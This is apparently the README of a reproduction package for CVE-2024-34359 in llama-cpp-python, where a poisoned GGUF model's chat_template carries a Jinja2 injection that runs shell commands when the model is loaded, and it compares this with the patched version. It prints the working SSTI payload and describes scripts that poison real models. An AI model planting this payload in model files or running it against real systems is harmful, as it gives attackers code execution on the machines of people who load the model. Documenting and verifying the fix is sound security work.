# Reproduction — CVE-2024-34359 ("Llama Drama")
### llama-cpp-python — Server-Side Template Injection (SSTI) → Remote Code Execution (RCE)

This environment reproduces the vulnerability **end to end** and verifies the
fix, by running the *identical, full attack chain* against two versions of
`llama-cpp-python`:

| Version  | Status     | Expected result                                          |
|----------|------------|----------------------------------------------------------|
| `0.2.71` | vulnerable | `id` executes on model load → **RCE CONFIRMED → VULNERABLE** |
| `0.2.72` | patched    | `SecurityError` → **sandbox blocks it → NOT VULNERABLE**    |

---

## The end-to-end attack chain

The reproduction walks the complete, realistic path — nothing is faked and no
internal class is called by hand. Each container/virtualenv does:

1. **Download a real model.** A genuine, fully working ~260K-parameter
   TinyStories model (`stories260K.gguf`) is fetched from a public model hub —
   the same thing a user does every day.
2. **Poison it** (`poison_model.py`). Every tensor of the model is copied
   *verbatim*, and only the `tokenizer.chat_template` metadata field is
   rewritten to carry a Jinja2 SSTI payload. The poisoned file still loads and
   generates text exactly like the original — it is indistinguishable to a
   casual victim.
3. **Victim runs the two ordinary lines** (`exploit_e2e.py`):

   ```python
   from llama_cpp import Llama
   llm = Llama(model_path="poisoned-model.gguf")
   llm.create_chat_completion(messages=[{"role": "user", "content": "hello"}])
   ```

   `Llama.__init__` reads `tokenizer.chat_template` from the model's own
   metadata and, on vulnerable versions, feeds it to a **non-sandboxed**
   `jinja2.Environment`. The instant `create_chat_completion()` renders the
   template, the attacker's command runs inside the victim process.

The injected payload is exactly the string an attacker plants in a poisoned
`.gguf`:

```jinja
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id; ...').read() }}
```

It walks Python's object graph (`self` → `__init__` → `__globals__` →
`__builtins__` → `__import__`) to reach the `os` module and execute an
arbitrary shell command. The command writes an **unambiguous, machine-checkable
proof file** to `/tmp/pwned_by_CVE-2024-34359` (containing `id` output); its
presence == arbitrary code executed.

---

## Option A — Docker (recommended)

Requirements: Docker with the Compose plugin.

```bash
cd reproduction
docker compose up --build
```

You will see two blocks of output. Expected (abridged):

```
cve-2024-34359-vulnerable  | [!!!] RCE CONFIRMED - loading a model and asking for a chat
cve-2024-34359-vulnerable  |       completion executed an attacker-controlled OS command.
cve-2024-34359-vulnerable  |       Proof file /tmp/pwned_by_CVE-2024-34359:
cve-2024-34359-vulnerable  |         uid=0(root) gid=0(root) groups=0(root)
cve-2024-34359-vulnerable  | RESULT: VULNERABLE

cve-2024-34359-patched     | [+] create_chat_completion raised SecurityError:
cve-2024-34359-patched     |     access to attribute '__init__' of 'TemplateReference' object is unsafe.
cve-2024-34359-patched     | [OK] No command executed - the Jinja2 sandbox blocked the payload.
cve-2024-34359-patched     | RESULT: NOT VULNERABLE (patched)
```

Run a single side if you prefer:

```bash
docker compose up --build vulnerable
docker compose up --build patched
```

## Option B — No Docker (local virtualenvs)

Requirements: Python 3.9+, `curl`, and a C toolchain (`cmake`, a compiler) in
case a prebuilt wheel is unavailable for your platform.

```bash
cd reproduction
./run_local.sh
```

This builds two isolated virtualenvs, downloads and poisons the model, and runs
`exploit_e2e.py` in each.

---

## Files

| File                     | Purpose                                                            |
|--------------------------|--------------------------------------------------------------------|
| `exploit_e2e.py`         | **End-to-end PoC**: loads the poisoned model via the public `Llama` API and triggers RCE. |
| `poison_model.py`        | Poisons a *real* GGUF model: copies all tensors, injects the SSTI `chat_template`. |
| `Dockerfile`             | Downloads + poisons the model at build time; `LLAMA_VERSION` picks vuln/patched. |
| `docker-compose.yml`     | Builds & runs both containers side by side.                        |
| `run_local.sh`           | Docker-free reproduction with two virtualenvs.                     |
| `exploit.py`             | Unit-level PoC: drives the internal `Jinja2ChatFormatter` directly (supporting evidence that the exact code path executes the command). |
| `make_malicious_gguf.py` | Illustrative: forges a minimal poisoned `.gguf` (metadata only).   |

`exploit.py` is kept as a focused, dependency-light confirmation that the
vulnerable rendering code path runs the command; `exploit_e2e.py` is the
complete attack a victim actually experiences.

---

## Cleanup

```bash
docker compose down --rmi local     # remove built images
rm -f /tmp/pwned_by_CVE-2024-34359  # remove the proof file
rm -f reproduction/clean-model.gguf reproduction/poisoned-model.gguf
rm -rf reproduction/.venv_*         # remove local virtualenvs
```
